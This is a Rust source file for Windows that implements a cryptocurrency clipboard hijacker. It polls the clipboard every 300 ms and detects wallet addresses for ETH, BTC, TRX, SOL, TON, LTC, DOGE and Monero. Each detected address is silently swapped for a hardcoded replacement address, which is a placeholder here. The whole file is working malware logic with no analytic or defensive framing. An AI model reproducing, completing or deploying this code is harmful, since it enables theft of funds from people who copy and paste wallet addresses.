use std::sync::Mutex;
use std::time::Duration;
use windows::Win32::System::DataExchange::{
    OpenClipboard, CloseClipboard, GetClipboardData, EmptyClipboard, SetClipboardData,
    IsClipboardFormatAvailable,
};
use windows::Win32::System::Memory::{GlobalAlloc, GlobalLock, GlobalUnlock, GlobalFree, GMEM_MOVEABLE};
use windows::Win32::Foundation::{HANDLE, HGLOBAL};
use windows::core::PCWSTR;
use winapi::um::winuser::{GetAsyncKeyState, VK_LBUTTON, VK_RBUTTON};

// адреса He
const ETH:  &str = "0x1111111111111111111111111111111111111111";
const BTC:  &str = "bc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx";
const TRX:  &str = "TXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
const SOL:  &str = "11111111111111111111111111111111";
const TON:  &str = "UQxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx";
const LTC:  &str = "ltc1qxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx";
const DOGE: &str = "DXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";
const XMR:  &str = "4XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX";

static LAST_CLIP: Mutex<String> = Mutex::new(String::new());

pub fn run() -> anyhow::Result<()> {
    loop {
        std::thread::sleep(Duration::from_millis(300));
        if let Ok(text) = read_clip() {
            if text.is_empty() { continue; }
            let mut last = LAST_CLIP.lock().unwrap();
            if *last == text { continue; }
            if let Some(repl) = detect_and_replace(&text) {
                write_clip(&repl)?;
                *last = repl;
            } else {
                *last = text;
            }
        }
    }
}

fn detect_and_replace(s: &str) -> Option<String> {
    let s = s.trim();
    // ETH
    if s.starts_with("0x") && s.len() == 42 && is_hex(&s[2..]) { return Some(ETH.into()); }
    // BTC
    if (s.starts_with("bc1") || s.starts_with('1') || s.starts_with('3')) && (s.len() >= 26 && s.len() <= 62) {
        if s.chars().all(|c| c.is_ascii_alphanumeric()) { return Some(BTC.into()); }
    }
    // TRX
    if s.starts_with('T') && s.len() == 34 && s.chars().all(|c| c.is_ascii_alphanumeric()) {
        return Some(TRX.into());
    }
    // SOL — 32-44 base58
    if s.len() >= 32 && s.len() <= 44 && s.chars().all(|c| "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz".contains(c)) {
        // не спутать с BTC
        if !s.starts_with('1') && !s.starts_with('3') && !s.starts_with("bc1") {
            return Some(SOL.into());
        }
    }
    // TON
    if (s.starts_with("EQ") || s.starts_with("UQ")) && s.len() == 48 {
        return Some(TON.into());
    }
    // LTC
    if s.starts_with("ltc1") || s.starts_with('L') || s.starts_with('M') {
        if s.len() >= 26 && s.len() <= 62 { return Some(LTC.into()); }
    }
    // DOGE
    if s.starts_with('D') && s.len() == 34 { return Some(DOGE.into()); }
    // XMR
    if s.starts_with('4') && s.len() == 95 { return Some(XMR.into()); }
    None
}

fn is_hex(s: &str) -> bool {
    s.chars().all(|c| c.is_ascii_hexdigit())
}

// --- WinAPI clipboard ---

fn read_clip() -> anyhow::Result<String> {
    unsafe {
        if OpenClipboard(None).is_err() { return Ok(String::new()); }
        let result = (|| {
            if IsClipboardFormatAvailable(13).is_err() { return Ok(String::new()); } // 13 = CF_UNICODETEXT
            let h = GetClipboardData(13)?;
            let hg = HGLOBAL(h.0);
            let ptr = GlobalLock(hg) as *const u16;
            if ptr.is_null() { return Ok(String::new()); }
            let mut len = 0;
            while *ptr.add(len) != 0 { len += 1; }
            let slice = std::slice::from_raw_parts(ptr, len);
            let s = String::from_utf16_lossy(slice);
            let _ = GlobalUnlock(hg);
            Ok::<String, anyhow::Error>(s)
        })();
        let _ = CloseClipboard();
        result
    }
}

fn write_clip(s: &str) -> anyhow::Result<()> {
    unsafe {
        if OpenClipboard(None).is_err() { return Ok(()); }
        let _ = EmptyClipboard();
        let wide: Vec<u16> = s.encode_utf16().chain(Some(0)).collect();
        let bytes = wide.len() * 2;
        let hg = GlobalAlloc(GMEM_MOVEABLE, bytes)?;
        let ptr = GlobalLock(hg) as *mut u16;
        std::ptr::copy_nonoverlapping(wide.as_ptr(), ptr, wide.len());
        let _ = GlobalUnlock(hg);
        SetClipboardData(13, HANDLE(hg.0))?;
        let _ = CloseClipboard();
    }
    Ok(())
}
